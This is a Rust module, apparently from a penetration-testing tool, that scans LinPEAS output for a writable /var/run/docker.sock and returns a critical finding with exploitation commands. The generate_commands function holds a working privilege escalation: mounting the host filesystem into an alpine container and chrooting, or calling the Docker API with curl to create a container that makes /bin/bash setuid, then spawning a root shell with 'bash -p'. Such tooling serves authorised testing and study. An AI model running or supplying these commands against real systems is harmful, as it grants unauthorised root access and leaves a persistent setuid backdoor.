//! Detect writable /var/run/docker.sock from LinPEAS output.

use regex::Regex;
use std::sync::OnceLock;

use crate::model::Finding;

const DOCKER_SOCK: &str = "/var/run/docker.sock";
const WINDOW: usize = 5;

fn writable_patterns() -> &'static [Regex; 5] {
    static RES: OnceLock<[Regex; 5]> = OnceLock::new();
    RES.get_or_init(|| {
        [
            Regex::new(r"(?i)Read\s+Write").unwrap(),
            Regex::new(r"(?i)\bwritable\b").unwrap(),
            Regex::new(r"srw-rw-rw-").unwrap(),
            Regex::new(r"srwxrwxrwx").unwrap(),
            Regex::new(r"(?i)High\s+risk.*writable").unwrap(),
        ]
    })
}

/// Return True if /var/run/docker.sock appears writable in the section text.
pub fn parse_docker_sock_section(section_text: &str) -> bool {
    let lines: Vec<&str> = section_text.lines().collect();
    for i in 0..lines.len() {
        if !lines[i].contains(DOCKER_SOCK) {
            continue;
        }
        let end = (i + WINDOW + 1).min(lines.len());
        let window_text = lines[i..end].join("\n");
        if writable_patterns().iter().any(|p| p.is_match(&window_text)) {
            return true;
        }
    }
    false
}

pub fn generate_commands() -> Vec<String> {
    vec![
        "# Method 1 — docker CLI (if available):".to_string(),
        "docker run -v /:/mnt --rm -it alpine chroot /mnt sh".to_string(),
        "# Method 2 — curl (no docker CLI needed):".to_string(),
        "curl -s --unix-socket /var/run/docker.sock http://localhost/images/json | python3 -m json.tool | grep RepoTags".to_string(),
        "curl -s --unix-socket /var/run/docker.sock -X POST http://localhost/containers/create -H 'Content-Type: application/json' -d '{\"Image\":\"alpine\",\"Cmd\":[\"/bin/sh\",\"-c\",\"chmod +s /mnt/bin/bash\"],\"HostConfig\":{\"Binds\":[\"/:/mnt\"]}}'".to_string(),
        "# Use container ID from above output, then start it:".to_string(),
        "curl -s --unix-socket /var/run/docker.sock -X POST http://localhost/containers/<ID>/start".to_string(),
        "/bin/bash -p".to_string(),
    ]
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    if !parse_docker_sock_section(section_text) {
        return Vec::new();
    }
    vec![Finding {
        severity: "CRITICAL".to_string(),
        ftype: "docker_sock".to_string(),
        commands: generate_commands(),
        ..Default::default()
    }]
}
